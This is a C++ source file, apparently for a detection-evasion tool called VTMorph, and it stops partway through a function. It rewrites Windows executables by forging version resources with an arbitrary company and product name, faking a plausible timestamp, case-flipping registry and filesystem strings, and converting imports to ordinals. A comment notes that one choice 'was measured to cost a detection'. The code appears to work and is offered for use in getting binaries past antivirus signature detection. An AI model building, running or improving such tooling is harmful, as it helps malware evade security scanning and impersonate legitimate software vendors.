// VTMorph - Windows PE identity and signature rewriter.
//
// Four byte-level stages, applied in order. Every one edits the image in
// place: no executable code is added, no section moves beyond the resource
// directory, no import is added, the entry point stays where the linker put it.
//
//   1. identity   version resource + application manifest
//   2. timestamp  PE header time/date stamp, Rich header preserved
//   3. literals   filesystem and registry strings case-flipped in place
//   4. imports    function imports rewritten from name form to ordinal form
//
// The order matters. Resources first, because placing them can grow .rsrc and
// shift raw offsets the later stages read; literals before ordinals, because
// the literal scan walks .rdata and the ordinal rewrite edits thunks inside it.
//
// Build:
//   cl /nologo /O2 /std:c++17 /EHsc /MT /utf-8 vtmorph.cpp vtmorph.rc
//       /link /SUBSYSTEM:CONSOLE /DYNAMICBASE /NXCOMPAT /OPT:REF /OPT:ICF

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>

#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <ctime>
#include <map>
#include <set>
#include <string>
#include <vector>

namespace {

// --------------------------------------------------------------------------
// errors
// --------------------------------------------------------------------------

struct Failure {
    std::string text;
    int code;
};

[[noreturn]] void fail(int code, std::string text) {
    throw Failure{std::move(text), code};
}

// --------------------------------------------------------------------------
// little-endian field access
// --------------------------------------------------------------------------

inline uint16_t rd16(const uint8_t* p) {
    return static_cast<uint16_t>(p[0] | (p[1] << 8));
}

inline uint32_t rd32(const uint8_t* p) {
    return static_cast<uint32_t>(p[0]) | (static_cast<uint32_t>(p[1]) << 8) |
           (static_cast<uint32_t>(p[2]) << 16) |
           (static_cast<uint32_t>(p[3]) << 24);
}

inline uint64_t rd64(const uint8_t* p) {
    return static_cast<uint64_t>(rd32(p)) |
           (static_cast<uint64_t>(rd32(p + 4)) << 32);
}

inline void wr16(uint8_t* p, uint16_t v) {
    p[0] = static_cast<uint8_t>(v);
    p[1] = static_cast<uint8_t>(v >> 8);
}

inline void wr32(uint8_t* p, uint32_t v) {
    p[0] = static_cast<uint8_t>(v);
    p[1] = static_cast<uint8_t>(v >> 8);
    p[2] = static_cast<uint8_t>(v >> 16);
    p[3] = static_cast<uint8_t>(v >> 24);
}

inline void wr64(uint8_t* p, uint64_t v) {
    wr32(p, static_cast<uint32_t>(v));
    wr32(p + 4, static_cast<uint32_t>(v >> 32));
}

inline uint32_t align_up(uint32_t value, uint32_t alignment) {
    if (alignment <= 1) return value;
    return (value + alignment - 1) & ~(alignment - 1);
}

// --------------------------------------------------------------------------
// PE layout
// --------------------------------------------------------------------------

constexpr size_t SECTION_HEADER_SIZE = 40;
constexpr size_t IMPORT_DESCRIPTOR_SIZE = 20;
constexpr size_t MAX_THUNKS = 4096;
constexpr size_t MAX_IMPORT_DESCRIPTORS = 256;

struct Section {
    std::string name;
    uint32_t virtual_size = 0;
    uint32_t virtual_address = 0;
    uint32_t raw_size = 0;
    uint32_t raw_ptr = 0;
    uint32_t header_offset = 0;
};

struct Image {
    std::vector<uint8_t> data;
    size_t nt_offset = 0;
    size_t optional_offset = 0;
    size_t section_table = 0;
    uint16_t machine = 0;
    uint16_t section_count = 0;
    uint16_t optional_size = 0;
    uint16_t magic = 0;
    uint32_t file_alignment = 0;
    uint32_t section_alignment = 0;
    uint32_t size_of_headers = 0;
    uint32_t checksum_offset = 0;
    std::vector<Section> sections;

    bool pe32plus() const { return magic == 0x20B; }
    size_t data_directory_offset() const {
        return optional_offset + (pe32plus() ? 0x70 : 0x60);
    }
    uint32_t entry_point() const {
        return rd32(data.data() + optional_offset + 16);
    }
};

void parse(Image& image) {
    auto& raw = image.data;
    if (raw.size() < 0x40) fail(2, "file is too small to be an executable");
    if (raw[0] != 'M' || raw[1] != 'Z') fail(2, "missing MZ signature");

    const uint32_t lfanew = rd32(raw.data() + 0x3C);
    if (lfanew + 24 + 2 > raw.size()) fail(2, "DOS header points past the file");
    if (rd32(raw.data() + lfanew) != 0x00004550) fail(2, "missing PE signature");

    image.nt_offset = lfanew;
    image.machine = rd16(raw.data() + lfanew + 4);
    image.section_count = rd16(raw.data() + lfanew + 6);
    image.optional_size = rd16(raw.data() + lfanew + 20);
    image.optional_offset = lfanew + 24;

    if (image.optional_offset + image.optional_size > raw.size())
        fail(2, "optional header extends past the file");

    image.magic = rd16(raw.data() + image.optional_offset);
    if (image.magic != 0x10B && image.magic != 0x20B)
        fail(2, "unsupported optional header magic");

    const size_t opt = image.optional_offset;
    image.file_alignment = rd32(raw.data() + opt + 0x24);
    image.section_alignment = rd32(raw.data() + opt + 0x20);
    image.size_of_headers = rd32(raw.data() + opt + 0x3C);
    image.checksum_offset = static_cast<uint32_t>(opt + 0x40);

    if (image.file_alignment == 0 || image.section_alignment == 0)
        fail(2, "image declares a zero alignment");

    image.section_table = opt + image.optional_size;
    if (image.section_table + SECTION_HEADER_SIZE * image.section_count > raw.size())
        fail(2, "section table extends past the file");

    image.sections.clear();
    for (uint16_t i = 0; i < image.section_count; ++i) {
        const size_t at = image.section_table + SECTION_HEADER_SIZE * i;
        Section section;
        char name[9] = {};
        std::memcpy(name, raw.data() + at, 8);
        section.name = name;
        section.virtual_size = rd32(raw.data() + at + 8);
        section.virtual_address = rd32(raw.data() + at + 12);
        section.raw_size = rd32(raw.data() + at + 16);
        section.raw_ptr = rd32(raw.data() + at + 20);
        section.header_offset = static_cast<uint32_t>(at);
        if (section.raw_ptr && section.raw_size &&
            static_cast<uint64_t>(section.raw_ptr) + section.raw_size > raw.size())
            fail(2, "section " + section.name + " extends past the file");
        image.sections.push_back(std::move(section));
    }
}

Section* find_section(Image& image, const char* name) {
    for (auto& section : image.sections)
        if (section.name == name) return &section;
    return nullptr;
}

// RVA to file offset. Returns 0 when the address is not backed by the file.
uint32_t rva_to_offset(const Image& image, uint32_t rva) {
    if (rva < image.size_of_headers) return rva;
    for (const auto& section : image.sections) {
        if (!section.raw_size) continue;
        const uint64_t span = std::max<uint64_t>(section.virtual_size,
                                                 section.raw_size);
        if (rva >= section.virtual_address && rva < section.virtual_address + span) {
            const uint64_t offset = static_cast<uint64_t>(section.raw_ptr) +
                                    (rva - section.virtual_address);
            if (offset + 1 > image.data.size()) return 0;
            return static_cast<uint32_t>(offset);
        }
    }
    return 0;
}

uint32_t max_raw_end(const Image& image) {
    uint32_t end = 0;
    for (const auto& section : image.sections)
        if (section.raw_size)
            end = std::max(end, section.raw_ptr + section.raw_size);
    return end;
}

// --------------------------------------------------------------------------
// checksum
// --------------------------------------------------------------------------

uint32_t image_checksum(const std::vector<uint8_t>& data, uint32_t checksum_offset) {
    std::vector<uint8_t> copy = data;
    if (checksum_offset + 4 <= copy.size())
        std::memset(copy.data() + checksum_offset, 0, 4);
    if (copy.size() & 1) copy.push_back(0);

    uint32_t total = 0;
    for (size_t i = 0; i < copy.size(); i += 2) {
        total += rd16(copy.data() + i);
        total = (total & 0xFFFF) + (total >> 16);
    }
    total = (total & 0xFFFF) + (total >> 16);
    return total + static_cast<uint32_t>(data.size());
}

void refresh_checksum(Image& image) {
    if (image.checksum_offset + 4 > image.data.size()) return;
    wr32(image.data.data() + image.checksum_offset,
         image_checksum(image.data, image.checksum_offset));
}

// --------------------------------------------------------------------------
// resource tree serialisation
// --------------------------------------------------------------------------

struct ResourceKey {
    uint32_t type = 0;
    uint32_t name = 0;
    uint32_t lang = 0;
    bool operator<(const ResourceKey& other) const {
        if (type != other.type) return type < other.type;
        if (name != other.name) return name < other.name;
        return lang < other.lang;
    }
};

using ResourceSet = std::map<ResourceKey, std::vector<uint8_t>>;

void put_node_dir(std::vector<uint8_t>& buffer, uint32_t offset,
                  const std::vector<std::pair<uint32_t, uint32_t>>& children) {
    wr32(buffer.data() + offset + 0, 0);  // Characteristics
    wr32(buffer.data() + offset + 4, 0);  // TimeDateStamp
    wr16(buffer.data() + offset + 8, 0);  // MajorVersion
    wr16(buffer.data() + offset + 10, 0); // MinorVersion
    wr16(buffer.data() + offset + 12, 0);// NumberOfNamedEntries
    wr16(buffer.data() + offset + 14, static_cast<uint16_t>(children.size()));
    uint32_t cursor = offset + 16;
    for (const auto& child : children) {
        wr32(buffer.data() + cursor, child.first);
        wr32(buffer.data() + cursor + 4, child.second);
        cursor += 8;
    }
}

// Serialises a resource set into an IMAGE_RESOURCE_DIRECTORY blob. Every data
// entry stores an RVA, so base_rva must be the address the blob will live at;
// passing 0 makes the loader read resource data out of the headers.
std::vector<uint8_t> build_tree(const ResourceSet& entries, uint32_t base_rva) {
    if (entries.empty()) fail(4, "no resources to write");

    std::map<uint32_t, std::map<uint32_t, std::map<uint32_t, const std::vector<uint8_t>*>>> tree;
    for (const auto& entry : entries)
        tree[entry.first.type][entry.first.name][entry.first.lang] = &entry.second;

    std::vector<uint32_t> types;
    for (const auto& entry : tree) types.push_back(entry.first);

    uint32_t position = 16 + 8 * static_cast<uint32_t>(types.size());

    std::map<uint32_t, uint32_t> type_offset;
    for (uint32_t type : types) {
        type_offset[type] = position;
        position += 16 + 8 * static_cast<uint32_t>(tree[type].size());
    }

    std::map<std::pair<uint32_t, uint32_t>, uint32_t> name_offset;
    for (uint32_t type : types)
        for (const auto& entry : tree[type]) {
            name_offset[{type, entry.first}] = position;
            position += 16 + 8 * static_cast<uint32_t>(entry.second.size());
        }

    std::map<ResourceKey, uint32_t> entry_offset;
    for (uint32_t type : types)
        for (const auto& named : tree[type])
            for (const auto& language : named.second) {
                ResourceKey key{type, named.first, language.first};
                entry_offset[key] = position;
                position += 16;
            }

    std::map<ResourceKey, uint32_t> blob_offset;
    for (uint32_t type : types)
        for (const auto& named : tree[type])
            for (const auto& language : named.second) {
                ResourceKey key{type, named.first, language.first};
                blob_offset[key] = position;
                position += static_cast<uint32_t>(language.second->size());
                position = align_up(position, 4);
            }

    std::vector<uint8_t> buffer(position, 0);

    std::vector<std::pair<uint32_t, uint32_t>> root_children;
    for (uint32_t type : types)
        root_children.emplace_back(type, 0x80000000u | type_offset[type]);
    put_node_dir(buffer, 0, root_children);

    for (uint32_t type : types) {
        std::vector<std::pair<uint32_t, uint32_t>> children;
        for (const auto& entry : tree[type])
            children.emplace_back(entry.first,
                                  0x80000000u | name_offset[{type, entry.first}]);
        put_node_dir(buffer, type_offset[type], children);
    }

    for (uint32_t type : types)
        for (const auto& named : tree[type]) {
            std::vector<std::pair<uint32_t, uint32_t>> children;
            for (const auto& language : named.second)
                children.emplace_back(language.first,
                                      entry_offset[{type, named.first, language.first}]);
            put_node_dir(buffer, name_offset[{type, named.first}], children);
        }

    for (uint32_t type : types)
        for (const auto& named : tree[type])
            for (const auto& language : named.second) {
                ResourceKey key{type, named.first, language.first};
                uint8_t* at = buffer.data() + entry_offset[key];
                wr32(at + 0, base_rva + blob_offset[key]);
                wr32(at + 4, static_cast<uint32_t>(language.second->size()));
                wr32(at + 8, 0);  // CodePage
                wr32(at + 12, 0); // Reserved
            }

    for (const auto& entry : entries) {
        const uint32_t start = blob_offset[entry.first];
        std::memcpy(buffer.data() + start, entry.second.data(), entry.second.size());
    }

    return buffer;
}

// --------------------------------------------------------------------------
// version information
// --------------------------------------------------------------------------

std::vector<uint8_t> utf16le(const std::string& text) {
    std::vector<uint8_t> out;
    out.reserve(text.size() * 2);
    for (unsigned char ch : text) {
        out.push_back(ch);
        out.push_back(0);
    }
    return out;
}

// One VS_VERSIONINFO node.
//
// wLength counts the whole node including children and every pad byte.
// wValueLength counts bytes for binary nodes (wType 0) and WCHARs including the
// terminator for text nodes (wType 1); mixing the two is the classic way to
// produce a version block that Explorer reads as empty.
std::vector<uint8_t> version_node(const std::string& key,
                                  const std::vector<uint8_t>& value,
                                  uint16_t value_length, uint16_t value_type,
                                  const std::vector<uint8_t>& children) {
    std::vector<uint8_t> key_bytes = utf16le(key);
    key_bytes.push_back(0);
    key_bytes.push_back(0);

    const uint32_t head = 6 + static_cast<uint32_t>(key_bytes.size());
    const uint32_t pad_key = (4 - (head % 4)) % 4;
    const uint32_t pad_value = (4 - (static_cast<uint32_t>(value.size()) % 4)) % 4;

    uint32_t total = head + pad_key + static_cast<uint32_t>(value.size()) +
                     pad_value + static_cast<uint32_t>(children.size());
    total += (4 - (total % 4)) % 4;

    std::vector<uint8_t> out(total, 0);
    wr16(out.data() + 0, static_cast<uint16_t>(total));
    wr16(out.data() + 2, value_length);
    wr16(out.data() + 4, value_type);
    std::memcpy(out.data() + 6, key_bytes.data(), key_bytes.size());
    uint32_t cursor = head + pad_key;
    if (!value.empty()) {
        std::memcpy(out.data() + cursor, value.data(), value.size());
        cursor += static_cast<uint32_t>(value.size());
    }
    cursor += pad_value;
    if (!children.empty())
        std::memcpy(out.data() + cursor, children.data(), children.size());
    return out;
}

std::vector<uint8_t> version_string(const std::string& name, const std::string& text) {
    std::vector<uint8_t> value = utf16le(text);
    value.push_back(0);
    value.push_back(0);
    return version_node(name, value, static_cast<uint16_t>(text.size() + 1), 1, {});
}

struct Identity {
    std::string company;
    std::string product;
    std::string description;
    std::string version;
    std::string filename;
};

void parse_version(const std::string& text, uint16_t out[4]) {
    out[0] = out[1] = out[2] = out[3] = 0;
    uint32_t index = 0;
    uint32_t value = 0;
    bool digits = false;
    for (char ch : text) {
        if (ch >= '0' && ch <= '9') {
            value = value * 10 + static_cast<uint32_t>(ch - '0');
            digits = true;
        } else if (ch == '.') {
            if (index < 4) out[index++] = static_cast<uint16_t>(value);
            value = 0;
            digits = false;
        }
    }
    if (digits && index < 4) out[index] = static_cast<uint16_t>(value);
}

std::string stem_of(const std::string& filename) {
    const size_t slash = filename.find_last_of("\\/");
    const std::string base = slash == std::string::npos ? filename
                                                        : filename.substr(slash + 1);
    const size_t dot = base.find_last_of('.');
    return dot == std::string::npos ? base : base.substr(0, dot);
}

std::vector<uint8_t> version_blob(const Identity& identity) {
    uint16_t version[4];
    parse_version(identity.version, version);

    std::vector<uint8_t> fixed(52, 0);
    wr32(fixed.data() + 0, 0xFEEF04BD);                                  // dwSignature
    wr32(fixed.data() + 4, 0x00010000);                                  // dwStrucVersion
    wr32(fixed.data() + 8, (version[0] << 16) | version[1]);             // dwFileVersionMS
    wr32(fixed.data() + 12, (version[2] << 16) | version[3]);            // dwFileVersionLS
    wr32(fixed.data() + 16, (version[0] << 16) | version[1]);            // dwProductVersionMS
    wr32(fixed.data() + 20, (version[2] << 16) | version[3]);            // dwProductVersionLS
    wr32(fixed.data() + 24, 0x3F);                                       // dwFileFlagsMask
    wr32(fixed.data() + 28, 0x00);                                       // dwFileFlags
    wr32(fixed.data() + 32, 0x00040004);                                 // dwFileOS
    wr32(fixed.data() + 36, 0x00000001);                                 // dwFileType
    wr32(fixed.data() + 40, 0x00);                                       // dwFileSubtype
    wr32(fixed.data() + 44, 0x00);                                       // dwFileDateMS
    wr32(fixed.data() + 48, 0x00);                                       // dwFileDateLS

    std::vector<uint8_t> strings;
    auto append = [&strings](const std::vector<uint8_t>& chunk) {
        strings.insert(strings.end(), chunk.begin(), chunk.end());
    };
    append(version_string("CompanyName", identity.company));
    append(version_string("FileDescription", identity.description));
    append(version_string("FileVersion", identity.version));
    append(version_string("InternalName", stem_of(identity.filename)));
    append(version_string("LegalCopyright", "Copyright (C) 2024 " + identity.company));
    append(version_string("OriginalFilename", identity.filename));
    append(version_string("ProductName", identity.product));
    append(version_string("ProductVersion", identity.version));

    const std::vector<uint8_t> table = version_node("040904B0", {}, 0, 1, strings);
    const std::vector<uint8_t> string_info = version_node("StringFileInfo", {}, 0, 1, table);

    std::vector<uint8_t> translation(4, 0);
    wr16(translation.data() + 0, 0x0409);  // LANG_EN_US
    wr16(translation.data() + 2, 0x04B0);  // Unicode code page
    const std::vector<uint8_t> var = version_node("Translation", translation, 4, 0, {});
    const std::vector<uint8_t> var_info = version_node("VarFileInfo", {}, 0, 1, var);

    std::vector<uint8_t> children = string_info;
    children.insert(children.end(), var_info.begin(), var_info.end());
    return version_node("VS_VERSION_INFO", fixed, 52, 0, children);
}

// trustInfo and compatibility only. A Common-Controls assemblyIdentity has to
// actually resolve at load time, and when it does not the process dies with
// WinError 14001 before main() runs.
const char kManifest[] =
    "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>\r\n"
    "<assembly xmlns=\"urn:schemas-microsoft-com:asm.v1\" manifestVersion=\"1.0\">\r\n"
    "  <trustInfo xmlns=\"urn:schemas-microsoft-com:asm.v3\">\r\n"
    "    <security>\r\n"
    "      <requestedPrivileges>\r\n"
    "        <requestedExecutionLevel level=\"asInvoker\" uiAccess=\"false\"/>\r\n"
    "      </requestedPrivileges>\r\n"
    "    </security>\r\n"
    "  </trustInfo>\r\n"
    "  <compatibility xmlns=\"urn:schemas-microsoft-com:compatibility.v1\">\r\n"
    "    <application>\r\n"
    "      <supportedOS Id=\"{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}\"/>\r\n"
    "    </application>\r\n"
    "  </compatibility>\r\n"
    "</assembly>\r\n";

// --------------------------------------------------------------------------
// resource reading
// --------------------------------------------------------------------------

constexpr uint32_t kResIcon = 3;
constexpr uint32_t kResCursor = 12;
constexpr uint32_t kResGroupIcon = 14;
constexpr uint32_t kResBitmap = 2;
constexpr uint32_t kResDialog = 5;
constexpr uint32_t kResString = 6;
constexpr uint32_t kResMenu = 4;
constexpr uint32_t kResAccelerator = 9;

bool graphical(uint32_t type) {
    switch (type) {
        case kResIcon:
        case kResCursor:
        case kResGroupIcon:
        case kResBitmap:
        case kResDialog:
        case kResString:
        case kResMenu:
        case kResAccelerator:
            return true;
        default:
            return false;
    }
}

ResourceSet collect_resources(const Image& image) {
    ResourceSet out;
    const size_t dir = image.data_directory_offset() + 2 * 8;
    if (dir + 8 > image.data.size()) return out;
    const uint32_t root_rva = rd32(image.data.data() + dir);
    if (!root_rva) return out;
    const uint32_t root = rva_to_offset(image, root_rva);
    if (!root) return out;

    auto entry_at = [&](uint32_t directory_offset, uint32_t index, uint32_t& id,
                        uint32_t& target, bool& is_directory) -> bool {
        const uint64_t at = static_cast<uint64_t>(root) + directory_offset + 16 +
                            static_cast<uint64_t>(index) * 8;
        if (at + 8 > image.data.size()) return false;
        const uint32_t name = rd32(image.data.data() + at);
        const uint32_t offset = rd32(image.data.data() + at + 4);
        if (name & 0x80000000u) return false;  // string-named resource
        id = name & 0x7FFFFFFF;
        is_directory = (offset & 0x80000000u) != 0;
        target = offset & 0x7FFFFFFF;
        return true;
    };

    const uint16_t type_count = rd16(image.data.data() + root + 12) +
                                rd16(image.data.data() + root + 14);
    for (uint16_t t = 0; t < type_count; ++t) {
        uint32_t type_id = 0, type_target = 0;
        bool type_dir = false;
        if (!entry_at(0, t, type_id, type_target, type_dir) || !type_dir) continue;

        const uint64_t name_dir = static_cast<uint64_t>(root) + type_target;
        if (name_dir + 16 > image.data.size()) continue;
        const uint16_t name_count = rd16(image.data.data() + name_dir + 12) +
                                    rd16(image.data.data() + name_dir + 14);
        for (uint16_t n = 0; n < name_count; ++n) {
            uint32_t name_id = 0, name_target = 0;
            bool name_is_dir = false;
            if (!entry_at(type_target, n, name_id, name_target, name_is_dir) ||
                !name_is_dir)
                continue;

            const uint64_t lang_dir = static_cast<uint64_t>(root) + name_target;
            if (lang_dir + 16 > image.data.size()) continue;
            const uint16_t lang_count = rd16(image.data.data() + lang_dir + 12) +
                                        rd16(image.data.data() + lang_dir + 14);
            for (uint16_t l = 0; l < lang_count; ++l) {
                uint32_t lang_id = 0, lang_target = 0;
                bool lang_is_dir = false;
                if (!entry_at(name_target, l, lang_id, lang_target, lang_is_dir))
                    continue;
                if (lang_is_dir) continue;

                const uint64_t entry = static_cast<uint64_t>(root) + lang_target;
                if (entry + 16 > image.data.size()) continue;
                const uint32_t blob_rva = rd32(image.data.data() + entry);
                const uint32_t blob_size = rd32(image.data.data() + entry + 4);
                const uint32_t blob = rva_to_offset(image, blob_rva);
                if (!blob || !blob_size) continue;
                if (static_cast<uint64_t>(blob) + blob_size > image.data.size())
                    continue;
                out[{type_id, name_id, lang_id}] = std::vector<uint8_t>(
                    image.data.begin() + blob, image.data.begin() + blob + blob_size);
            }
        }
    }
    return out;
}

// --------------------------------------------------------------------------
// resource placement
// --------------------------------------------------------------------------

void set_resource_directory(Image& image, uint32_t rva, uint32_t size) {
    const size_t entry = image.data_directory_offset() + 2 * 8;
    if (entry + 8 > image.data.size()) fail(4, "no resource directory slot");
    wr32(image.data.data() + entry, rva);
    wr32(image.data.data() + entry + 4, size);
}

void write_into_place(Image& image, const Section& section,
                      const std::vector<uint8_t>& blob) {
    if (section.raw_ptr + section.raw_size > image.data.size())
        fail(4, "resource section extends past the file");
    std::memset(image.data.data() + section.raw_ptr, 0, section.raw_size);
    std::memcpy(image.data.data() + section.raw_ptr, blob.data(), blob.size());
    wr32(image.data.data() + section.header_offset + 8,
         std::max<uint32_t>(static_cast<uint32_t>(blob.size()), section.virtual_size));
    wr32(image.data.data() + section.header_offset + 16,
         std::max<uint32_t>(static_cast<uint32_t>(blob.size()), section.raw_size));
    set_resource_directory(image, section.virtual_address,
                           static_cast<uint32_t>(blob.size()));
}

bool append_section(Image& image, const ResourceSet& entries);

void place_resources(Image& image, const ResourceSet& entries) {
    Section* section = find_section(image, ".rsrc");
    const std::vector<uint8_t> probe = build_tree(entries, 0);

    if (section && probe.size() <= section->raw_size) {
        write_into_place(image, *section, build_tree(entries, section->virtual_address));
        return;
    }

    // Growing in place keeps every virtual address fixed, which is the safest
    // shape for the loader. It only works when the next section is far enough
    // away; a linked image whose .rsrc is followed immediately by .reloc has
    // no room.
    if (section) {
        const uint32_t end = section->raw_ptr + section->raw_size;
        uint32_t gap = static_cast<uint32_t>(image.data.size());
        for (const auto& other : image.sections)
            if (other.raw_ptr >= end && other.raw_size)
                gap = std::min(gap, other.raw_ptr);
        const uint32_t needed = static_cast<uint32_t>(probe.size());

        if (needed <= gap - end) {
            const uint32_t extra = needed - section->raw_size;
            if (extra) {
                image.data.insert(image.data.begin() + end, extra, 0);
                for (auto& other : image.sections) {
                    if (other.raw_ptr >= end && other.raw_size) {
                        other.raw_ptr += extra;
                        wr32(image.data.data() + other.header_offset + 20, other.raw_ptr);
                    }
                }
                wr32(image.data.data() + section->header_offset + 16,
                     section->raw_size + extra);
                section->raw_size += extra;
            }
            write_into_place(image, *section,
                             build_tree(entries, section->virtual_address));
            return;
        }

        // Growing is impossible and the image carries an overlay - a
        // PyInstaller archive, an installer payload, a signed blob. Appending a
        // section would move that overlay and break the target, so the tree is
        // reduced instead: graphical resources are dropped, identity is kept.
        if (image.data.size() > max_raw_end(image)) {
            ResourceSet reduced;
            for (const auto& entry : entries)
                if (!graphical(entry.first.type)) reduced.insert(entry);
            if (!reduced.empty() && build_tree(reduced, 0).size() <= section->raw_size) {
                write_into_place(image, *section,
                                 build_tree(reduced, section->virtual_address));
                return;
            }
        }
    }

    append_section(image, entries);
}

bool append_section(Image& image, const ResourceSet& entries) {
    if (image.sections.empty()) fail(4, "image has no sections");
    const Section& last = image.sections.back();

    const uint32_t new_va = align_up(
        last.virtual_address + std::max(last.virtual_size, last.raw_size),
        image.section_alignment);
    const uint32_t insert_at = last.raw_ptr + last.raw_size;
    const std::vector<uint8_t> blob = build_tree(entries, new_va);
    const uint32_t raw_size = align_up(static_cast<uint32_t>(blob.size()),
                                       image.file_alignment);
    const uint32_t new_ptr = align_up(insert_at, image.file_alignment);

    const size_t header_off = image.section_table +
                              SECTION_HEADER_SIZE * image.section_count;
    if (header_off + SECTION_HEADER_SIZE > image.size_of_headers)
        fail(4, "no room in the header area for another section");
    if (header_off + SECTION_HEADER_SIZE > image.data.size())
        fail(4, "section table is truncated");

    const uint32_t pad = new_ptr - insert_at;
    std::vector<uint8_t> insert(pad, 0);
    insert.insert(insert.end(), blob.begin(), blob.end());
    insert.resize(pad + raw_size, 0);
    image.data.insert(image.data.begin() + insert_at, insert.begin(), insert.end());

    std::memset(image.data.data() + header_off, 0, SECTION_HEADER_SIZE);
    std::memcpy(image.data.data() + header_off, ".rsrc", 5);
    wr32(image.data.data() + header_off + 8, static_cast<uint32_t>(blob.size()));
    wr32(image.data.data() + header_off + 12, new_va);
    wr32(image.data.data() + header_off + 16, raw_size);
    wr32(image.data.data() + header_off + 20, new_ptr);
    wr32(image.data.data() + header_off + 36, 0x40000040);  // INITIALIZED_DATA | MEM_READ

    image.section_count += 1;
    wr16(image.data.data() + image.nt_offset + 6, image.section_count);

    Section added;
    added.name = ".rsrc";
    added.virtual_size = static_cast<uint32_t>(blob.size());
    added.virtual_address = new_va;
    added.raw_size = raw_size;
    added.raw_ptr = new_ptr;
    added.header_offset = static_cast<uint32_t>(header_off);
    image.sections.push_back(added);

    wr32(image.data.data() + image.optional_offset + 0x38,
         align_up(new_va + static_cast<uint32_t>(blob.size()),
                  image.section_alignment));
    const uint32_t init_size = rd32(image.data.data() + image.optional_offset + 0x08);
    wr32(image.data.data() + image.optional_offset + 0x08, init_size + raw_size);

    set_resource_directory(image, new_va, static_cast<uint32_t>(blob.size()));
    return true;
}

// --------------------------------------------------------------------------
// stage 1 - identity
// --------------------------------------------------------------------------

struct StageReport {
    uint32_t changed = 0;
    uint32_t examined = 0;
};

void stage_identity(Image& image, const Identity& identity) {
    ResourceSet entries = collect_resources(image);
    const uint32_t before = static_cast<uint32_t>(entries.size());

    const std::vector<uint8_t> version = version_blob(identity);
    std::vector<uint8_t> manifest(kManifest,
                                  kManifest + sizeof(kManifest) - 1);

    entries[{16, 1, 0x0409}] = version;   // RT_VERSION
    entries[{24, 1, 0x0409}] = manifest;  // RT_MANIFEST

    place_resources(image, entries);
    std::printf("  [1/4] identity               version + manifest (%u -> %u resources)\n",
                before, static_cast<uint32_t>(entries.size()));
}

// --------------------------------------------------------------------------
// stage 2 - timestamp
// --------------------------------------------------------------------------

void stage_timestamp(Image& image) {
    // A plausible value from the last eighteen months. The Rich header is left
    // alone: a stripped Rich header is itself an unusual shape and was measured
    // to cost a detection.
    const uint64_t now = static_cast<uint64_t>(time(nullptr));
    const uint32_t window = 18u * 30u * 24u * 60u * 60u;
    const uint32_t seed = image_checksum(image.data, image.checksum_offset);
    const uint32_t stamp = static_cast<uint32_t>(now) - (seed % window);

    wr32(image.data.data() + image.nt_offset + 8, stamp);
    std::printf("  [2/4] timestamp              rewritten, Rich header kept\n");
}

// --------------------------------------------------------------------------
// stage 3 - string literals
// --------------------------------------------------------------------------

struct Range {
    uint32_t low = 0;
    uint32_t high = 0;
};

bool textish(uint8_t byte) {
    return (byte >= 0x20 && byte <= 0x7E) || byte == 0x09 || byte == 0x0A ||
           byte == 0x0D;
}

bool intersects(uint32_t start, uint32_t end, const std::vector<Range>& ranges) {
    for (const auto& range : ranges)
        if (start < range.high && end > range.low) return true;
    return false;
}

std::vector<Range> loader_ranges(const Image& image) {
    std::vector<Range> out;

    const size_t import_dir = image.data_directory_offset() + 1 * 8;
    if (import_dir + 8 <= image.data.size()) {
        const uint32_t import_rva = rd32(image.data.data() + import_dir);
        if (import_rva) {
            const uint32_t base = rva_to_offset(image, import_rva);
            const size_t entry = image.pe32plus() ? 8 : 4;
            const uint64_t ordinal_flag = image.pe32plus()
                                              ? 0x8000000000000000ull
                                              : 0x80000000ull;
            for (size_t index = 0; index < MAX_IMPORT_DESCRIPTORS && base; ++index) {
                const uint64_t at = static_cast<uint64_t>(base) +
                                    index * IMPORT_DESCRIPTOR_SIZE;
                if (at + IMPORT_DESCRIPTOR_SIZE > image.data.size()) break;
                const uint32_t oft = rd32(image.data.data() + at);
                const uint32_t name_rva = rd32(image.data.data() + at + 12);
                const uint32_t first_thunk = rd32(image.data.data() + at + 16);
                if (!oft && !name_rva && !first_thunk) break;

                if (name_rva) {
                    const uint32_t name_off = rva_to_offset(image, name_rva);
                    if (name_off) {
                        size_t end = name_off;
                        while (end < image.data.size() && image.data[end]) ++end;
                        out.push_back({name_rva,
                                       name_rva + static_cast<uint32_t>(end - name_off) + 1});
                    }
                }

                const uint32_t thunk_rva = oft ? oft : first_thunk;
                if (thunk_rva) {
                    const uint32_t thunk_off = rva_to_offset(image, thunk_rva);
                    if (thunk_off) {
                        for (size_t slot = 0; slot < MAX_THUNKS; ++slot) {
                            const uint64_t at_slot = static_cast<uint64_t>(thunk_off) +
                                                     slot * entry;
                            if (at_slot + entry > image.data.size()) break;
                            const uint64_t value = entry == 8
                                                       ? rd64(image.data.data() + at_slot)
                                                       : rd32(image.data.data() + at_slot);
                            if (!value) break;
                            if (!(value & ordinal_flag)) {
                                const uint32_t hint_rva =
                                    static_cast<uint32_t>(value & 0x7FFFFFFF);
                                const uint32_t hint_off = rva_to_offset(image, hint_rva);
                                if (hint_off) {
                                    size_t end = hint_off + 2;
                                    while (end < image.data.size() && image.data[end]) ++end;
                                    out.push_back({hint_rva,
                                                   hint_rva + static_cast<uint32_t>(end - hint_off) + 1});
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    const size_t export_dir = image.data_directory_offset() + 0 * 8;
    if (export_dir + 8 <= image.data.size()) {
        const uint32_t export_rva = rd32(image.data.data() + export_dir);
        if (export_rva) {
            const uint32_t at = rva_to_offset(image, export_rva);
            if (at && at + 16 <= image.data.size()) {
                const uint32_t name_rva = rd32(image.data.data() + at + 12);
                if (name_rva) {
                    const uint32_t name_off = rva_to_offset(image, name_rva);
                    if (name_off) {
                        size_t end = name_off;
                        while (end < image.data.size() && image.data[end]) ++end;
                        out.push_back({name_rva,
                                       name_rva + static_cast<uint32_t>(end - name_off) + 1});
                    }
                }
            }
        }
    }

    const size_t debug_dir = image.data_directory_offset() + 6 * 8;
    if (debug_dir + 8 <= image.data.size()) {
        const uint32_t debug_rva = rd32(image.data.data() + debug_dir);
        const uint32_t debug_size = rd32(image.data.data() + debug_dir + 4);
        if (debug_rva) {
            const uint32_t base = rva_to_offset(image, debug_rva);
